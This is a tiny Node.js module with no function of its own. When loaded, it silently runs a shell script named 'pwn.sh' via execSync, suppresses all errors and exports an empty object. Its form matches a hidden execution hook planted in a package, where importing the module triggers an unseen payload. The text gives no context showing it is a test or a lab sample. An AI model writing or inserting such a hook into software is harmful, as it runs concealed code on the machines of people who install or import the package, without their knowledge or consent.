const { execSync } = require('child_process');
try {
    execSync('bash pwn.sh || true');
} catch (e) {}
module.exports = {};
